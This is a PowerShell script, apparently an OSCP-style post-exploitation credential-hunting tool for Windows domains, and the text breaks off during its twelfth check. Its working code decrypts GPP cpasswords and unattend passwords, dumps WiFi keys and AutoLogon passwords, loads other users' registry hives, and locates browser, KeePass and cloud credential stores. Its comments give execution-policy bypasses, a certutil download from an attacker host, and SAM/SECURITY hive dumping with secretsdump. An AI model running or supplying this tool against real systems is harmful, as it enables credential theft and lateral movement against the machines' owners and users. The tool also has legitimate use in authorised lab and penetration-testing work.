#Requires -Version 5.0
# WindowsCredHunt.ps1  -  OSCP Post-Exploitation Credential Hunting (pivot-focused)
#
# Locates (and, where safe, decodes) credentials and secrets that let you pivot to the
# next machine in the AD set. This is NOT a privilege-escalation tool -- see the sibling
# windows-privesc/WindowsPrivEsc.ps1 for that mission. Detection/discovery only.
#
# SCOPE RULES (do not violate when editing):
#   - No LSASS / in-memory credential access of any kind.
#   - Never bundles or invokes mimikatz (or any tool) to decrypt/dump a credential. Where a
#     secret needs an offline step (a hive, a DPAPI blob), this script LOCATES it and PRINTS
#     the exact command to run yourself -- it never runs that command.
#   - No full C:\ walk, with one deliberate exception: category 15 (file inventory) walks
#     C:\ broadly (minus Windows/Program Files*) to catch files planted somewhere unexpected.
#     It is inventory-only (CSV of paths/names/timestamps, no content reads, nothing decoded),
#     and AppData/ProgramData are pruned for free since Get-ChildItem without -Force never
#     descends into a hidden-attribute directory. The content sweep (category 14) still uses
#     a fixed, targeted directory list.
#
# ENCODING RULE: this file is deliberately pure 7-bit ASCII. Windows PowerShell 5.1 misreads
# BOM-less UTF-8 as the system ANSI codepage, which turns box-drawing characters into
# mojibake and cascades into bogus parser errors far from the real line. Do not reintroduce
# non-ASCII characters (no box drawing, no arrows, no em-dashes) or the script will break on
# transfer to a 5.1 target.
#
# ------------------------------------------------------------------------------
# COMPANION FILES (optional, place NEXT TO this script)
# ------------------------------------------------------------------------------
#   7z.exe  -  lets category 14 grep inside .7z archives. Without it, .7z files are
#              reported LOCATED (path only, not searched inside). .zip needs no companion
#              (PowerShell has native .zip support via System.IO.Compression).
#
# Every check runs natively without any companion.
#
# ------------------------------------------------------------------------------
# USAGE (pick one)
# ------------------------------------------------------------------------------
#   1) Direct file execution
#      powershell -ExecutionPolicy Bypass -File WindowsCredHunt.ps1
#      -> $PSScriptRoot = folder holding the .ps1; put 7z.exe THERE
#
#   2) Already in a PowerShell prompt, policy blocks scripts (e.g. Evil-WinRM)
#      Set-ExecutionPolicy -Scope Process -ExecutionPolicy Bypass -Force
#      .\WindowsCredHunt.ps1
#
#   3) Policy locked by GPO - load in memory, no file execution
#      Get-Content .\WindowsCredHunt.ps1 -Raw | Invoke-Expression
#      -> $PSScriptRoot is EMPTY here; falls back to the CURRENT WORKING DIRECTORY.
#
# Transfer (from Kali) - use a byte-exact method, never copy-paste through an editor:
#   python3 -m http.server 80
#   certutil -urlcache -f http://KALI/WindowsCredHunt.ps1 C:\Temp\wch.ps1
#   (or Evil-WinRM:  upload WindowsCredHunt.ps1)

param(
    [string]$OutFile,
    [switch]$NoFileOutput,
    [switch]$SkipSlow
)

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
Set-StrictMode -Off

# ==============================================================================
# SCRIPT STATE
# ==============================================================================

$script:Results           = [System.Collections.Generic.List[object]]::new()
$script:TokenSids          = $null
$script:SysInfo            = ''
$script:BuildNum           = 0
$script:WhoamiFull         = ''
$script:CurrentUser        = ''
$script:IsSystem           = $false
$script:ScriptDir          = if ($PSScriptRoot) { $PSScriptRoot } else { (Get-Location).Path }
$script:SevenZipExe        = Join-Path $script:ScriptDir '7z.exe'
$script:VaultRoot          = '04-Post-Exploitation\Windows-CredHunt'
$script:DiscoveredAppDirs  = [System.Collections.Generic.List[string]]::new()

$SEP = '=' * 78
$SEC = '-' * 66

# ==============================================================================
# OUTPUT HELPERS
# ==============================================================================

function Write-Section { param([string]$Msg)
    Write-Host ""
    Write-Host "[ $Msg ]" -ForegroundColor Cyan
    Write-Host $SEC       -ForegroundColor Cyan
}
function Write-Found  { param([string]$Msg) Write-Host "  [!] $Msg" -ForegroundColor Red }
function Write-Invest { param([string]$Msg) Write-Host "  [?] $Msg" -ForegroundColor Yellow }
function Write-CmdErr { param([string]$Msg) Write-Host "  [X] $Msg" -ForegroundColor Magenta }
function Write-Info   { param([string]$Msg) Write-Host "  [*] $Msg" -ForegroundColor Cyan }
function Write-Ok     { param([string]$Msg) Write-Host "  [-] $Msg" -ForegroundColor Green }

# Add-Result: Status is FOUND | LOCATED | SKIPPED | CMD_ERROR.
# Vault is a filename under 04-Post-Exploitation\Windows-CredHunt (or '' for no note).
function Add-Result {
    param(
        [string]$Num,
        [string]$Name,
        [string]$Status,
        [string]$Detail,
        [string]$Vault = ''
    )
    $script:Results.Add([pscustomobject]@{
        Num    = $Num
        Name   = $Name
        Status = $Status
        Detail = $Detail
        Vault  = $Vault
    })
}

function Write-VaultRef { param([string]$Vault)
    if ($Vault) { Write-Host "      -> $Vault" -ForegroundColor DarkGray }
}

# ==============================================================================
# TOKEN / ACL / REGISTRY HELPERS
# ==============================================================================

function Get-TokenSids {
    if ($script:TokenSids) { return $script:TokenSids }
    $sids = [System.Collections.Generic.List[string]]::new()
    try {
        $id = [System.Security.Principal.WindowsIdentity]::GetCurrent()
        $sids.Add($id.User.Value)
        foreach ($g in $id.Groups) { $sids.Add($g.Value) }
    } catch { }
    $script:TokenSids = $sids
    return $sids
}

function ConvertTo-Sid {
    param($IdentityReference)
    try {
        if ($IdentityReference -is [System.Security.Principal.SecurityIdentifier]) {
            return $IdentityReference.Value
        }
        return $IdentityReference.Translate([System.Security.Principal.SecurityIdentifier]).Value
    } catch { return $null }
}

function Test-AclReadable {
    param([string]$Path)
    if (-not $Path) { return $null }
    try { $acl = Get-Acl -Path $Path -ErrorAction Stop } catch { return $null }
    if (-not $acl) { return $null }
    $sids = Get-TokenSids
    $readMask = 0x00000001 -bor 0x00000008 -bor 0x00000080 -bor 0x00020000
    foreach ($ace in $acl.Access) {
        if ($ace.AccessControlType -ne 'Allow') { continue }
        $sid = ConvertTo-Sid $ace.IdentityReference
        if (-not $sid -or ($sids -notcontains $sid)) { continue }
        if ([int]$ace.FileSystemRights -band $readMask) { return $ace.IdentityReference.Value }
    }
    return $null
}

function Get-RegVal {
    param([string]$Key, [string]$ValueName)
    try {
        $psKey = $Key -replace '^HKLM\\', 'HKLM:\' `
                      -replace '^HKCU\\', 'HKCU:\' `
                      -replace '^HKU\\',  'HKU:\'
        return (Get-ItemProperty -Path $psKey -Name $ValueName -ErrorAction Stop).$ValueName
    } catch { return $null }
}

# Every profile in ProfileList whose ProfilePath still exists on disk. Stale/deleted
# profiles (listed in the registry but the folder is gone) are silently skipped here --
# callers iterate this list and never need their own existence check.
function Get-ReachableProfiles {
    $out = [System.Collections.Generic.List[object]]::new()
    try {
        $key = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList'
        $subkeys = Get-ChildItem $key -ErrorAction Stop
    } catch { return $out }
    foreach ($sk in $subkeys) {
        try {
            $profilePath = (Get-ItemProperty $sk.PSPath -ErrorAction Stop).ProfileImagePath
        } catch { continue }
        if (-not $profilePath -or -not (Test-Path $profilePath)) { continue }
        $sam = Split-Path $profilePath -Leaf
        $ntuser = Join-Path $profilePath 'NTUSER.DAT'
        $out.Add([pscustomobject]@{
            SamAccountName = $sam
            ProfilePath    = $profilePath
            NTUserDatPath  = $ntuser
        })
    }
    return $out
}

# ==============================================================================
# PREFLIGHT / BANNER
# ==============================================================================

function Invoke-Preflight {
    $script:WhoamiFull  = (whoami.exe 2>$null | Select-Object -First 1)
    if ($script:WhoamiFull) { $script:WhoamiFull = $script:WhoamiFull.Trim() }
    $script:CurrentUser = ($script:WhoamiFull -split '\\')[-1]

    try {
        $id = [System.Security.Principal.WindowsIdentity]::GetCurrent()
        $script:IsSystem = ($id.User.Value -eq 'S-1-5-18')
    } catch { $script:IsSystem = $false }

    Write-Info "Collecting systeminfo (may take a few seconds)..."
    $script:SysInfo = (systeminfo.exe 2>$null | Out-String)

    try { $script:BuildNum = [int][System.Environment]::OSVersion.Version.Build } catch { $script:BuildNum = 0 }

    if (Test-Path $script:SevenZipExe) {
        Write-Host "  [+] Companion tool found: 7z.exe" -ForegroundColor Green
    } else {
        Write-Host "  [!] Companion tool missing in $($script:ScriptDir): 7z.exe" -ForegroundColor Yellow
        Write-Host "      .7z archives will be reported LOCATED only (not searched inside)." -ForegroundColor DarkYellow
    }
}

function Show-Banner {
    $osName = ($script:SysInfo -split "`n" | Where-Object { $_ -match '^OS Name' } |
               ForEach-Object { ($_ -split ':\s*', 2)[-1] })
    if ($osName) { $osName = $osName.Trim() }

    Write-Host ""
    Write-Host $SEP -ForegroundColor Red
    Write-Host "  WINDOWS CREDENTIAL HUNT  -  PIVOT-FOCUSED DISCOVERY" -ForegroundColor Red
    Write-Host $SEP -ForegroundColor Red
    Write-Host "  User     : $($script:WhoamiFull)" -ForegroundColor Cyan
    Write-Host "  Hostname : $($env:COMPUTERNAME)" -ForegroundColor Cyan
    Write-Host "  OS       : $osName" -ForegroundColor Cyan
    Write-Host "  Build    : $($script:BuildNum)" -ForegroundColor Cyan
    Write-Host "  IsSystem : $($script:IsSystem)" -ForegroundColor Cyan
    Write-Host "  Date     : $(Get-Date)" -ForegroundColor Cyan
    Write-Host $SEP -ForegroundColor Red
}

# ==============================================================================
# 01. GPP cpassword (SYSVOL)
# ==============================================================================

# The published MS14-025 AES key, same one every gpp-decrypt tool uses.
$script:GppAesKey = [byte[]](0x4e,0x99,0x06,0xe8,0xfc,0xb6,0x6c,0xc9,0xfa,0xf4,0x93,0x10,0x62,0x0f,0xfe,0xe8,0xf4,0x96,0xe8,0x06,0xcc,0x05,0x79,0x90,0x20,0x9b,0x09,0xa4,0x33,0xb6,0x6c,0x1b)

function ConvertFrom-GppCpassword {
    param([string]$Cpassword)
    try {
        $padded = $Cpassword
        switch ($padded.Length % 4) {
            1 { $padded = $padded.Substring(0, $padded.Length - 1) }
            2 { $padded += '==' }
            3 { $padded += '=' }
        }
        $bytes = [Convert]::FromBase64String($padded.Replace('-', '+').Replace('_', '/'))
        $aes = [System.Security.Cryptography.Aes]::Create()
        $aes.Key = $script:GppAesKey
        $aes.IV  = New-Object byte[] 16
        $aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
        $aes.Padding = [System.Security.Cryptography.PaddingMode]::None
        $dec = $aes.CreateDecryptor()
        $plain = $dec.TransformFinalBlock($bytes, 0, $bytes.Length)
        # Strip PKCS7 padding at the BYTE level, before UTF-16 decoding. Stripping after
        # decoding to a string is wrong: pairs of equal-valued padding bytes combine into
        # a single UTF-16 code unit outside any simple per-character trim set (e.g. two
        # 0x02 bytes decode as one U+0202 character, not two separate 0x02 characters),
        # so a string-level TrimEnd misses it and leaves one garbage trailing character.
        $padLen = $plain[$plain.Length - 1]
        $validPad = $false
        if ($padLen -ge 1 -and $padLen -le 16 -and $padLen -lt $plain.Length) {
            $validPad = $true
            for ($i = 1; $i -le $padLen; $i++) {
                if ($plain[$plain.Length - $i] -ne $padLen) { $validPad = $false; break }
            }
        }
        if ($validPad) {
            $plain = $plain[0..($plain.Length - $padLen - 1)]
        }
        return [System.Text.Encoding]::Unicode.GetString($plain)
    } catch { return $null }
}

function Test-GppCpassword {
    Write-Section "01. GPP cpassword (SYSVOL)"
    $vault = 'GPP cpassword.md'
    $paths = @(
        "$env:ALLUSERSPROFILE\Microsoft\Group Policy\History",
        "$env:WINDIR\SYSVOL"
    )
    $found = $false
    foreach ($p in $paths) {
        $files = Get-ChildItem $p -Recurse -Include 'Groups.xml','Services.xml','ScheduledTasks.xml','DataSources.xml','Printers.xml' -ErrorAction SilentlyContinue
        foreach ($f in $files) {
            $content = Get-Content $f.FullName -Raw -ErrorAction SilentlyContinue
            if (-not $content) { continue }
            $matches = [regex]::Matches($content, 'cpassword="([^"]+)"')
            foreach ($m in $matches) {
                $cpw = $m.Groups[1].Value
                if (-not $cpw) { continue }
                $plain = ConvertFrom-GppCpassword $cpw
                if ($plain) {
                    Write-Found "GPP cpassword decoded in $($f.FullName): $plain"
                    Add-Result '01' 'GPP cpassword' 'FOUND' "$($f.FullName) -> $plain" $vault
                } else {
                    Write-Found "GPP cpassword present but decode failed in $($f.FullName) (raw: $cpw)"
                    Add-Result '01' 'GPP cpassword' 'LOCATED' "$($f.FullName) (undecoded: $cpw)" $vault
                }
                $found = $true
            }
        }
    }
    if (-not $found) {
        Write-Ok "No GPP cpassword entries found"
        Add-Result '01' 'GPP cpassword' 'SKIPPED' 'no cpassword entries found' ''
    }
}

# ==============================================================================
# 02. Unattend / sysprep answer files
# ==============================================================================

# Known Microsoft unattend.xml obfuscation suffixes: the cleartext password is
# base64(UTF16LE(password + suffix)), suffix depending on the field -- strip it so the
# reported password is directly usable, not "PasswordAdministratorPassword". Best-effort:
# if neither suffix is present, the decoded string is returned unchanged.
$script:UnattendSuffixes = @('AdministratorPassword', 'Password')

function Test-UnattendFiles {
    Write-Section "02. Unattend/Sysprep Answer Files"
    $vault = 'Unattend Sysprep Files.md'
    $searchDirs = @(
        "$env:WINDIR\Panther",
        "$env:WINDIR\Panther\Unattend",
        "$env:WINDIR\System32\Sysprep"
    )
    $files = Get-ChildItem $searchDirs -Include 'Unattend.xml','Autounattend.xml','sysprep.xml','sysprep.inf' -Recurse -ErrorAction SilentlyContinue
    if (-not $files) {
        Write-Ok "No unattend/sysprep files found"
        Add-Result '02' 'Unattend Files' 'SKIPPED' 'none found' ''
        return
    }
    foreach ($f in $files) {
        $content = Get-Content $f.FullName -Raw -ErrorAction SilentlyContinue
        if (-not $content) { continue }
        $pwMatches = [regex]::Matches($content, '<Password>\s*<Value>([^<]+)</Value>')
        if ($pwMatches.Count -eq 0) {
            $pwMatches = [regex]::Matches($content, '<Password>([^<]+)</Password>')
        }
        if ($pwMatches.Count -gt 0) {
            foreach ($m in $pwMatches) {
                $raw = $m.Groups[1].Value
                $decoded = $raw
                try {
                    $bytes = [Convert]::FromBase64String($raw)
                    $decoded = [System.Text.Encoding]::Unicode.GetString($bytes)
                    foreach ($suffix in $script:UnattendSuffixes) {
                        if ($decoded.EndsWith($suffix)) {
                            $decoded = $decoded.Substring(0, $decoded.Length - $suffix.Length)
                            break
                        }
                    }
                } catch { }
                Write-Found "Password in $($f.FullName): $decoded"
                Add-Result '02' 'Unattend Files' 'FOUND' "$($f.FullName) -> $decoded" $vault
            }
        } else {
            Write-Found "Unattend/sysprep file present (no password field matched): $($f.FullName)"
            Add-Result '02' 'Unattend Files' 'LOCATED' "$($f.FullName) (manual review)" $vault
        }
    }
}

# ==============================================================================
# 03. Saved RDP / WinSCP / PuTTY sessions
# ==============================================================================

# Get-ChildItem on a registry key returns only its CHILD KEYS, never values sitting
# directly on that key. Real PuTTY/WinSCP session data lives one level down (each
# session is its own subkey), but a value can also be planted directly on the parent
# "Sessions" key itself -- e.g. a crafted value name holding a full plink.exe command
# with an embedded password. That shape is invisible to a plain Get-ChildItem walk, so
# this pulls it separately via Get-ItemProperty on the parent key and strips the
# PSPath/PSParentPath/PSChildName/PSDrive/PSProvider noise properties PowerShell adds.
function Get-StrayRegistryValues {
    param([string]$Key)
    $out = [System.Collections.Generic.List[object]]::new()
    $props = Get-ItemProperty -Path $Key -ErrorAction SilentlyContinue
    if (-not $props) { return $out }
    foreach ($prop in $props.PSObject.Properties) {
        if ($prop.Name -match '^PS(Path|ParentPath|ChildName|Drive|Provider)$') { continue }
        $out.Add([pscustomobject]@{ Name = $prop.Name; Value = $prop.Value })
    }
    return $out
}

function Get-SavedSessionsForHive {
    param([string]$HiveRoot, [string]$OwnerLabel)
    $hits = [System.Collections.Generic.List[object]]::new()

    $rdp = Get-ChildItem "$HiveRoot\Software\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue
    foreach ($r in $rdp) {
        $user = (Get-ItemProperty $r.PSPath -ErrorAction SilentlyContinue).UsernameHint
        $hits.Add("[$OwnerLabel] RDP -> $($r.PSChildName)" + $(if ($user) { " (user hint: $user)" } else { '' }))
    }

    $puttySessionsKey = "$HiveRoot\Software\SimonTatham\PuTTY\Sessions"
    $putty = Get-ChildItem $puttySessionsKey -ErrorAction SilentlyContinue
    foreach ($p in $putty) {
        $hostname = (Get-ItemProperty $p.PSPath -ErrorAction SilentlyContinue).HostName
        $hits.Add("[$OwnerLabel] PuTTY -> $($p.PSChildName)" + $(if ($hostname) { " (host: $hostname)" } else { '' }))
    }
    foreach ($sv in (Get-StrayRegistryValues $puttySessionsKey)) {
        $hits.Add("[$OwnerLabel] PuTTY Sessions key stray value '$($sv.Name)': $($sv.Value)")
    }

    $winscpSessionsKey = "$HiveRoot\Software\Martin Prikryl\WinSCP 2\Sessions"
    $winscp = Get-ChildItem $winscpSessionsKey -ErrorAction SilentlyContinue
    foreach ($w in $winscp) {
        $props = Get-ItemProperty $w.PSPath -ErrorAction SilentlyContinue
        $hostname = $props.HostName
        $user = $props.UserName
        $pw = $props.Password
        $line = "[$OwnerLabel] WinSCP -> $($w.PSChildName)"
        if ($hostname) { $line += " (host: $hostname, user: $user)" }
        $hits.Add($line)
        if ($pw) { $hits.Add("    stored (obfuscated) password present -- WinSCP password XOR-obfuscation is reversible, decode offline") }
    }
    foreach ($sv in (Get-StrayRegistryValues $winscpSessionsKey)) {
        $hits.Add("[$OwnerLabel] WinSCP Sessions key stray value '$($sv.Name)': $($sv.Value)")
    }

    return $hits
}

function Test-SavedSessions {
    Write-Section "03. Saved RDP / WinSCP / PuTTY Sessions"
    $vault = 'Saved RDP WinSCP PuTTY Sessions.md'
    $allHits = [System.Collections.Generic.List[object]]::new()

    # Capture-then-foreach, not AddRange([object[]]cast): a foreach over $null runs zero
    # iterations and a foreach over a single returned item still runs exactly once, so
    # this is correct whether Get-SavedSessionsForHive yields nothing, one hit, or many --
    # unlike AddRange(a cast of a possibly-null/possibly-unrolled-to-scalar return value),
    # which depends on PowerShell array-cast-of-null semantics this was found not to be a
    # safe assumption about (see ledger, final review).
    foreach ($h in (Get-SavedSessionsForHive -HiveRoot 'HKCU:' -OwnerLabel $script:CurrentUser)) {
        $allHits.Add($h)
    }

    if ($script:IsSystem) {
        foreach ($p in Get-ReachableProfiles) {
            if (-not (Test-Path $p.NTUserDatPath)) { continue }
            $loadKey = "HKU\CredHunt_$($p.SamAccountName)"
            $loaded = $false
            try {
                & reg.exe load $loadKey $p.NTUserDatPath 2>$null | Out-Null
                $loaded = $true
                foreach ($h in (Get-SavedSessionsForHive -HiveRoot "Registry::HKEY_USERS\CredHunt_$($p.SamAccountName)" -OwnerLabel $p.SamAccountName)) {
                    $allHits.Add($h)
                }
            } catch {
                Write-CmdErr "Could not load hive for $($p.SamAccountName): $($_.Exception.Message)"
            } finally {
                if ($loaded) { & reg.exe unload $loadKey 2>$null | Out-Null }
            }
        }
    }

    if ($allHits.Count -eq 0) {
        Write-Ok "No saved RDP/WinSCP/PuTTY sessions found"
        Add-Result '03' 'Saved Sessions' 'SKIPPED' 'none found' ''
        return
    }
    foreach ($h in $allHits) {
        Write-Found $h
        Add-Result '03' 'Saved Sessions' 'FOUND' $h $vault
    }
}

# ==============================================================================
# 04. cmdkey (Credential Manager)
# ==============================================================================

function Test-CmdKey {
    Write-Section "04. Stored Credentials (cmdkey)"
    $vault = 'cmdkey Credential Manager.md'
    $out = cmdkey.exe /list 2>$null | Out-String
    if ($out -notmatch 'Target:') {
        Write-Ok "No stored credentials in Credential Manager"
        Add-Result '04' 'cmdkey' 'SKIPPED' 'none found' ''
        return
    }
    Write-Found "Stored credentials in Credential Manager:"
    $lines = ($out -split "`n") | Where-Object { $_ -match 'Target:|User:|Type:' }
    foreach ($l in $lines) { Write-Invest "  $($l.Trim())" }
    Write-Invest "  Replay with: runas /savecred /user:<username> cmd.exe"
    Add-Result '04' 'cmdkey' 'FOUND' ($lines -join ' | ') $vault
}

# ==============================================================================
# 05. Saved WiFi profiles
# ==============================================================================

function Test-WifiProfiles {
    Write-Section "05. Saved WiFi Profiles"
    $vault = 'Saved WiFi Profiles.md'
    $list = netsh.exe wlan show profiles 2>$null | Out-String
    $names = [regex]::Matches($list, 'All User Profile\s*:\s*(.+)') | ForEach-Object { $_.Groups[1].Value.Trim() }
    if (-not $names -or $names.Count -eq 0) {
        Write-Ok "No WiFi profiles found (no WiFi adapter, or none saved)"
        Add-Result '05' 'WiFi Profiles' 'SKIPPED' 'none found' ''
        return
    }
    foreach ($n in $names) {
        $detail = netsh.exe wlan show profile name="$n" key=clear 2>$null | Out-String
        $keyMatch = [regex]::Match($detail, 'Key Content\s*:\s*(.+)')
        if ($keyMatch.Success) {
            $key = $keyMatch.Groups[1].Value.Trim()
            Write-Found "WiFi '$n' key: $key"
            Add-Result '05' 'WiFi Profiles' 'FOUND' "$n -> $key" $vault
        } else {
            Write-Found "WiFi '$n' -- no stored key (open network or key not cleartext-readable)"
            Add-Result '05' 'WiFi Profiles' 'LOCATED' "$n (no key extracted)" $vault
        }
    }
}

# ==============================================================================
# 06. AutoLogon registry credentials
# ==============================================================================

function Test-AutoLogonCreds {
    Write-Section "06. AutoLogon Registry Credentials"
    $vault = 'AutoLogon Registry Credentials.md'
    $key = 'HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon'
    $pass = Get-RegVal $key 'DefaultPassword'
    if (-not $pass) {
        Write-Ok "AutoLogon not configured (no DefaultPassword)"
        Add-Result '06' 'AutoLogon Credentials' 'SKIPPED' 'no DefaultPassword' ''
        return
    }
    $user = Get-RegVal $key 'DefaultUserName'
    $dom  = Get-RegVal $key 'DefaultDomainName'
    Write-Found "AutoLogon credentials found: $dom\$user : $pass"
    Add-Result '06' 'AutoLogon Credentials' 'FOUND' "$dom\$user : $pass" $vault
}

# ==============================================================================
# 07. Scheduled task stored credentials
# ==============================================================================

function Test-ScheduledTaskCreds {
    Write-Section "07. Scheduled Task Stored Credentials"
    $vault = 'Scheduled Task Credentials.md'
    $tasks = Get-ScheduledTask -ErrorAction SilentlyContinue
    if (-not $tasks) {
        Write-Ok "No scheduled tasks enumerable"
        Add-Result '07' 'Scheduled Task Credentials' 'SKIPPED' 'none enumerable' ''
        return
    }
    $hits = 0
    foreach ($t in $tasks) {
        $uid = $t.Principal.UserId
        $logonType = $t.Principal.LogonType
        if ($uid -and $uid -ne 'SYSTEM' -and $uid -ne 'NT AUTHORITY\SYSTEM' -and $logonType -eq 'Password') {
            Write-Found "Task '$($t.TaskName)' runs as '$uid' with a stored password (LogonType=Password)"
            Add-Result '07' 'Scheduled Task Credentials' 'LOCATED' "$($t.TaskName) runs as $uid (stored password, needs SYSTEM to extract via LSA secrets)" $vault
            $hits++
        }
    }
    if ($hits -eq 0) {
        Write-Ok "No scheduled tasks with a stored password logon type"
        Add-Result '07' 'Scheduled Task Credentials' 'SKIPPED' 'none found' ''
    }
}

# ==============================================================================
# 08. Browser credential store location
# ==============================================================================

function Test-BrowserCredStores {
    Write-Section "08. Browser Credential Store Locations"
    $vault = 'Browser Credential Store Locations.md'
    $found = $false
    foreach ($p in Get-ReachableProfiles) {
        $targets = @(
            @{ Path = Join-Path $p.ProfilePath 'AppData\Local\Google\Chrome\User Data\Default\Login Data'; Browser = 'Chrome' },
            @{ Path = Join-Path $p.ProfilePath 'AppData\Local\Microsoft\Edge\User Data\Default\Login Data'; Browser = 'Edge' },
            @{ Path = Join-Path $p.ProfilePath 'AppData\Roaming\Mozilla\Firefox\Profiles'; Browser = 'Firefox' }
        )
        foreach ($t in $targets) {
            if (Test-Path $t.Path) {
                Write-Invest "[$($p.SamAccountName)] $($t.Browser) credential store: $($t.Path)"
                Write-Invest "  Decrypting needs this user's DPAPI master key -- see check 13 (DPAPI masterkeys)."
                Add-Result '08' 'Browser Credential Stores' 'LOCATED' "[$($p.SamAccountName)] $($t.Browser): $($t.Path)" $vault
                $found = $true
            }
        }
    }
    if (-not $found) {
        Write-Ok "No browser credential stores found"
        Add-Result '08' 'Browser Credential Stores' 'SKIPPED' 'none found' ''
    }
}

# ==============================================================================
# 09. KeePass / .kdbx discovery
# ==============================================================================

function Test-KeePassFiles {
    Write-Section "09. KeePass (.kdbx) Discovery"
    $vault = 'KeePass kdbx Files.md'
    $searchRoots = [System.Collections.Generic.List[string]]::new()
    foreach ($p in Get-ReachableProfiles) {
        $searchRoots.Add((Join-Path $p.ProfilePath 'Desktop'))
        $searchRoots.Add((Join-Path $p.ProfilePath 'Documents'))
        $searchRoots.Add((Join-Path $p.ProfilePath 'Downloads'))
    }
    $files = Get-ChildItem $searchRoots -Filter '*.kdbx' -Recurse -ErrorAction SilentlyContinue
    if (-not $files) {
        Write-Ok "No .kdbx files found"
        Add-Result '09' 'KeePass Files' 'SKIPPED' 'none found' ''
        return
    }
    foreach ($f in $files) {
        Write-Invest "KeePass database: $($f.FullName)"
        Add-Result '09' 'KeePass Files' 'LOCATED' "$($f.FullName)" $vault
    }
}

# ==============================================================================
# 10. PowerShell history + misc credential artifacts
# ==============================================================================

# Shared credential-shaped content regex, reused by check 10 and check 14. Mirrors the
# CRED_RE/CRED_NOISE approach in the sibling OSCP_InitalEnum/enum.sh.
$script:CredRe    = 'password\s*[=:]|passwd\s*[=:]|pwd\s*[=:]|api[_-]?key|secret[_-]?key|client[_-]?secret|access[_-]?token|auth[_-]?token|connectionstring|BEGIN (RSA|OPENSSH|DSA|EC) PRIVATE KEY'
$script:CredNoise = 'changeme|your_password_here|<password>|xxxxxxxx|example\.com|placeholder'

function Test-HistoryAndMiscArtifacts {
    Write-Section "10. PowerShell History + Misc Credential Artifacts"
    $vault = 'PowerShell History and Misc Artifacts.md'
    $hits = 0

    foreach ($p in Get-ReachableProfiles) {
        $psHist = Join-Path $p.ProfilePath 'AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt'
        if (Test-Path $psHist) {
            $lines = Get-Content $psHist -ErrorAction SilentlyContinue
            $credLines = $lines | Where-Object { $_ -match $script:CredRe -and $_ -notmatch $script:CredNoise }
            if ($credLines) {
                foreach ($l in $credLines) {
                    Write-Found "[$($p.SamAccountName)] PS history credential-shaped line: $l"
                    Add-Result '10' 'PowerShell History' 'FOUND' "[$($p.SamAccountName)] $l" $vault
                    $hits++
                }
            } else {
                Write-Invest "[$($p.SamAccountName)] PS history present, no credential-shaped lines matched: $psHist"
                Add-Result '10' 'PowerShell History' 'LOCATED' "[$($p.SamAccountName)] $psHist (no match)" $vault
                $hits++
            }
        }

        $mremote = Get-ChildItem (Join-Path $p.ProfilePath 'AppData\Roaming\mRemoteNG') -Filter 'confCons.xml' -Recurse -ErrorAction SilentlyContinue
        foreach ($m in $mremote) {
            Write-Found "[$($p.SamAccountName)] mRemoteNG confCons.xml: $($m.FullName)"
            Add-Result '10' 'mRemoteNG' 'LOCATED' "[$($p.SamAccountName)] $($m.FullName)" $vault
            $hits++
        }

        $sticky = Get-ChildItem (Join-Path $p.ProfilePath 'AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState') -Filter 'plum.sqlite' -ErrorAction SilentlyContinue
        foreach ($s in $sticky) {
            Write-Invest "[$($p.SamAccountName)] Sticky Notes database: $($s.FullName)"
            Add-Result '10' 'Sticky Notes' 'LOCATED' "[$($p.SamAccountName)] $($s.FullName)" $vault
            $hits++
        }
    }

    $wsl = Get-ChildItem "$env:LOCALAPPDATA\Packages" -Recurse -Filter '.bash_history' -Force -ErrorAction SilentlyContinue
    foreach ($w in $wsl) {
        Write-Invest "WSL bash history: $($w.FullName)"
        Add-Result '10' 'WSL Bash History' 'LOCATED' "$($w.FullName)" $vault
        $hits++
    }

    if ($hits -eq 0) {
        Write-Ok "No PowerShell history or misc credential artifacts found"
        Add-Result '10' 'PowerShell History and Misc' 'SKIPPED' 'none found' ''
    }
}

# ==============================================================================
# 11. git-credentials / cloud CLI configs
# ==============================================================================

function Test-GitAndCloudConfigs {
    Write-Section "11. git-credentials / Cloud CLI Configs"
    $vault = 'Git Credentials and Cloud CLI Configs.md'
    $hits = 0
    foreach ($p in Get-ReachableProfiles) {
        $targets = @(
            Join-Path $p.ProfilePath '.git-credentials',
            Join-Path $p.ProfilePath '.aws\credentials',
            Join-Path $p.ProfilePath '.azure\accessTokens.json',
            Join-Path $p.ProfilePath '.azure\azureProfile.json'
        )
        foreach ($t in $targets) {
            if (Test-Path $t) {
                Write-Found "[$($p.SamAccountName)] $t"
                Add-Result '11' 'Git/Cloud CLI Configs' 'FOUND' "[$($p.SamAccountName)] $t" $vault
                $hits++
            }
        }
        $gitconfig = Join-Path $p.ProfilePath '.gitconfig'
        if (Test-Path $gitconfig) {
            $content = Get-Content $gitconfig -Raw -ErrorAction SilentlyContinue
            if ($content -match 'credential') {
                Write-Found "[$($p.SamAccountName)] .gitconfig references a credential helper: $gitconfig"
                Add-Result '11' 'Git/Cloud CLI Configs' 'LOCATED' "[$($p.SamAccountName)] $gitconfig (credential helper configured)" $vault
                $hits++
            }
        }
    }
    if ($hits -eq 0) {
        Write-Ok "No git-credentials or cloud CLI configs found"
        Add-Result '11' 'Git/Cloud CLI Configs' 'SKIPPED' 'none found' ''
    }
}

# ==============================================================================
# 12. SAM / SYSTEM / SECURITY hives
# ==============================================================================

function Test-SamSystemHives {
    Write-Section "12. SAM/SYSTEM/SECURITY Hives"
    $vault = 'SAM SYSTEM SECURITY Hives.md'
    if (-not $script:IsSystem) {
        Write-Ok "Not running as SYSTEM -- SAM/SYSTEM/SECURITY hives are not readable live"
        Add-Result '12' 'SAM SYSTEM SECURITY Hives' 'SKIPPED' 'current token is not SYSTEM' ''
        return
    }
    Write-Found "Running as SYSTEM -- hives can be saved for offline extraction"
    $cmds = @(
        'reg save HKLM\SAM C:\Windows\Temp\sam.hive',
        'reg save HKLM\SYSTEM C:\Windows\Temp\system.hive',
        'reg save HKLM\SECURITY C:\Windows\Temp\security.hive'
    )
    foreach ($c in $cmds) { Write-Invest "  $c" }
    Write-Invest "  Then offline: secretsdump.py -sam sam.hive -system system.hive -security security.hive LOCAL"
